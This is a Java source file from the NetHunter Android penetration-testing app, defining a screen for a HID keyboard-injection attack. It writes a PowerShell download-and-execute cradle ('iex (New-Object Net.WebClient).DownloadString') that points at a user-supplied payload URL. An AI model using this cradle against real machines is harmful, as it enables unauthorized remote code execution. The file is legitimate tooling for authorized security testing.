package com.offsec.nethunter;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.view.LayoutInflater;
import android.view.View;
import android.view.View.OnClickListener;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;

import com.offsec.nethunter.utils.NhPaths;
import com.offsec.nethunter.utils.ShellExecuter;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

import androidx.annotation.Nullable;

public class HidPowershellHttpFragment extends HidFragment implements OnClickListener {
    private Context context;
    private String configFileUrlPath;

    @Override
    public void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        context = getContext();
        configFileUrlPath = NhPaths.CHROOT_PATH() + "/var/www/html/powershell-url";
    }

    @Override
    public View onCreateView(LayoutInflater inflater, ViewGroup container,
                             Bundle savedInstanceState) {
        View rootView = inflater.inflate(R.layout.hid_powershell_http, container, false);
        TextView powershellDescription = rootView.findViewById(R.id.hid_powershell_desc);
        SharedPreferences sharedpreferences = getActivity().getSharedPreferences(BuildConfig.APPLICATION_ID, Context.MODE_PRIVATE);
        boolean iswatch = sharedpreferences.getBoolean("running_on_wearos", false);
        if (iswatch) powershellDescription.setText("Powershell HTTP");
        Button b = rootView.findViewById(R.id.powershellOptionsUpdate);
        b.setOnClickListener(this);
        loadOptions(rootView);
        return rootView;
    }

    public void onClick(View v) {
        if (v.getId() == R.id.powershellOptionsUpdate) {
            if (getView() == null) {
                return;
            }
            ShellExecuter exe = new ShellExecuter();
            EditText newPayloadUrl = getView().getRootView().findViewById(R.id.payloadUrl);
            String newText = "iex (New-Object Net.WebClient).DownloadString(\"" + newPayloadUrl.getText() + "\"); ";

            boolean isSaved = exe.SaveFileContents(newText, configFileUrlPath);
            if (!isSaved) {
                NhPaths.showMessage(context, "Source not updated (configFileUrlPath)");
            }
        } else {
            NhPaths.showMessage(context, "Unknown click");
        }
    }

    private void loadOptions(final View rootView) {
        final EditText payloadUrl = rootView.findViewById(R.id.payloadUrl);
        final ShellExecuter exe = new ShellExecuter();

        new Thread(() -> {
            final String textUrl = exe.ReadFile_SYNC(configFileUrlPath);
            String regExPatPayloadUrl = "DownloadString\\(\"(.*)\"\\)";
            Pattern patternPayloadUrl = Pattern.compile(regExPatPayloadUrl, Pattern.MULTILINE);
            final Matcher matcherPayloadUrl = patternPayloadUrl.matcher(textUrl);

            payloadUrl.post(() -> {
                if (matcherPayloadUrl.find()) {
                    String payloadUrlValue = matcherPayloadUrl.group(1);
                    payloadUrl.setText(payloadUrlValue);
                }
            });
        }).start();
    }
}
